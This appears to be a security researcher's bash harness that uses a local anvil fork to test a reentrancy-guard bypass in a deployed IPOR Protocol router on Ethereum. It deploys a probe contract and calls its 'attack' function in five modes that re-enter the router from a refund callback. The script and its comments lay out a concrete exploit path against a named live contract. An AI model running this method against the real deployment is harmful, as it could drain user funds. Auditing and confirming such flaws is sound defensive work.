#!/usr/bin/env bash
# s10 reentrancy-window probe — falsifies/confirms S13 M-022b ("_delegate releases the
# shared lock unconditionally; guard defeat reachable from a contract caller's receive()").
#
# Deployed router (Sourcify match, IporProtocolRouterEthereum impl 0xcc735caf, solc 0.8.26):
#   fallback -> _delegate(impl) { impl.functionDelegateCall(msg.data);
#                                 _returnBackRemainingEth();   // posts to msg.sender only if status == ENTERED
#                                 _nonReentrantAfter(); }      // UNCONDITIONAL
#   _getRouterImplementation() calls _nonReentrantBefore() only for SINGLE state-changing selectors;
#   the 34 routed view selectors (lenses) never take the lock but still reach _nonReentrantAfter().
#   `paused(bytes4)` / `owner()` are native router functions: they never enter _delegate.
#
# Modes exercised from the refund callback (lock == ENTERED at that point):
#   0 : nested redeemFromAmmPoolStEth(this,1)                      -> expect IPOR_016 (lock held)
#   1 : routed view getIpTokenExchangeRate(stETH) then nested redeem -> expect a SERVICE error, not IPOR_016
#   2 : native view paused(0xdeadbeef) then nested redeem           -> expect IPOR_016 (control: no lock release)
#   3 : routed view then nested provideLiquidityEth(this,0.1 ETH)   -> expect SUCCESS (full mutating re-entry)
#   4 : UNROUTED selector (reverts inside _getRouterImplementation -> _delegate never runs)
#       then nested redeem                                           -> expect revert + IPOR_016 retained
# READ-ONLY: local anvil fork only. No transaction is ever sent to mainnet.
set -uo pipefail
export PATH=$HOME/.foundry/bin:$PATH
R="${RPC:-https://ethereum-rpc.publicnode.com}"
PORT="${PORT:-8611}"
A="http://127.0.0.1:$PORT"
BLOCK="${BLOCK:-$(cast block-number --rpc-url "$R")}"
STETH=0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84
ROUTER=0x16d104009964e694761C0bf09d7Be49B7E3C26fd
AMT=100000000000000000   # 0.1 ETH-equivalent per provide

call() { cast call "$@" --rpc-url "$A" | awk '{print $1}'; }
rpc()  { cast rpc "$@" --rpc-url "$A" | tr -d '"'; }
pp()   { python3 -c "import sys;print(f'{int(sys.argv[1])/1e18:.18f}')" "$1"; }
cleanup(){ [[ -n "${ANVIL_PID:-}" ]] && kill "$ANVIL_PID" 2>/dev/null; }
trap cleanup EXIT

echo "### fork $R @ block $BLOCK  port $PORT"
anvil --fork-url "$R" --fork-block-number "$BLOCK" --port "$PORT" --silent >/dev/null 2>&1 &
ANVIL_PID=$!
for i in $(seq 1 60); do cast chain-id --rpc-url "$A" >/dev/null 2>&1 && break; sleep 1; done

mkactor() { local j; j=$(cast wallet new --json); read A_ P_ < <(printf '%s' "$j" | python3 -c "import sys,json;d=json.load(sys.stdin);d=d['data'] if isinstance(d,dict) else d;print(d[0]['address'],d[0]['private_key'])"); \
            rpc anvil_setBalance "$A_" 0x8ac7230489e80000 >/dev/null; echo "$A_ $P_"; }
read ACT APK < <(mkactor)   # fresh key (M-027: never use anvil default accounts for ETH-delta tests)

P=/tmp/renprobe-$$
mkdir -p "$P/src"
cp "$(dirname "$0")/ReentrancyProbe.sol" "$P/src/"
printf '[profile.default]\nsolc = "0.8.26"\nsrc = "src"\nout = "out"\n' > "$P/foundry.toml"
DEPLOY=$(cd "$P" && forge create --rpc-url "$A" --private-key "$APK" --broadcast \
           src/ReentrancyProbe.sol:ReentrancyProbe --constructor-args "$ROUTER" "$STETH" 2>&1)
echo "$DEPLOY" | grep -E "Deployer|Deployed to|Transaction hash|Error" 
PROBE=$(printf '%s' "$DEPLOY" | awk '/Deployed to:/ {print $3}')
[[ -n "$PROBE" ]] || { echo "DEPLOY FAILED"; exit 1; }
echo "probe=$PROBE actor=$ACT"

# fund the probe so it can park 1 ETH in the router before each case
cast send "$PROBE" --value 5ether --private-key "$APK" --rpc-url "$A" --json >/dev/null 2>&1
echo "router ETH before cases = $(cast balance "$ROUTER" --rpc-url "$A")"

run_case() {
  local m=$1 label=$2
  # park 2x the provided amount in the router, then provide 1x -> 1x is refunded to the probe,
  # which is what runs receive() with the lock still ENTERED
  local out; out=$(cast send "$PROBE" 'attack(uint256,uint256,uint256)' "$m" "$AMT" 200000000000000000 \
                     --value 1 --private-key "$APK" --rpc-url "$A" --json 2>&1)
  local status reason; read status reason < <(printf '%s' "$out" | python3 -c "import sys,json
try:
  d=json.load(sys.stdin); print(d.get('status'), (d.get('revertReason') or '-'))
except Exception: print('SEND_ERROR','-')")
  echo "--- mode $m ($label)"
  echo "    outer tx: status=$status reason=$reason"
  local cb pk ns nok ret
  cb=$(call "$PROBE" 'callbacks()(uint256)')
  pk=$(call "$PROBE" 'preOk()(bool)'); nok=$(call "$PROBE" 'nestedOk()(bool)')
  ns=$(call "$PROBE" 'nestedSel()(bytes4)')
  ret=$(cast call "$PROBE" 'nestedRet()(bytes)' --rpc-url "$A")
  local ps; ps=$(call "$PROBE" 'preSel()(bytes4)')
  echo "    callbacks=$cb preOk=$pk preSel=$ps nestedOk=$nok nestedSel=$ns"
  echo "    nestedRet=$ret"
  python3 - "$ret" <<'PY'
import sys,binascii
h=sys.argv[1][2:] if sys.argv[1].startswith('0x') else sys.argv[1]
b=binascii.unhexlify(h)
if len(b)>=68:  # Error(string)
    off=int.from_bytes(b[4:36],'big'); ln=int.from_bytes(b[off:off+32],'big')
    print('    decoded: Error("%s")' % b[off+32:off+32+ln].decode('utf8','replace'))
elif len(b)>=36:
    print("    decoded: custom/panic data, word1=0x%s" % b[4:36].hex())
else:
    print("    decoded: empty revert data (len=%d)" % len(b))
PY
  echo "    probe ipstETH=$(call $IPT 'balanceOf(address)(uint256)' "$PROBE" 2>/dev/null)"
  echo "    router ETH after = $(cast balance "$ROUTER" --rpc-url "$A")  probe ETH = $(cast balance "$PROBE" --rpc-url "$A")"
}
IPT=0xc40431b6C510AeB45Fbb5e21E40D49F12b0c1F0c
echo "probe ipstETH at start = $(call "$IPT" 'balanceOf(address)(uint256)' "$PROBE")"

run_case 0 "no pre-call -> expect IPOR_016"
run_case 1 "routed view first -> expect guard gone"
run_case 2 "native view first -> expect IPOR_016 (control)"
run_case 3 "routed view + nested 0.1 ETH provide -> expect SUCCESS"
run_case 4 "unrouted selector first -> expect ROUTER_INVALID_SIGNATURE + lock retained"

echo "### done"
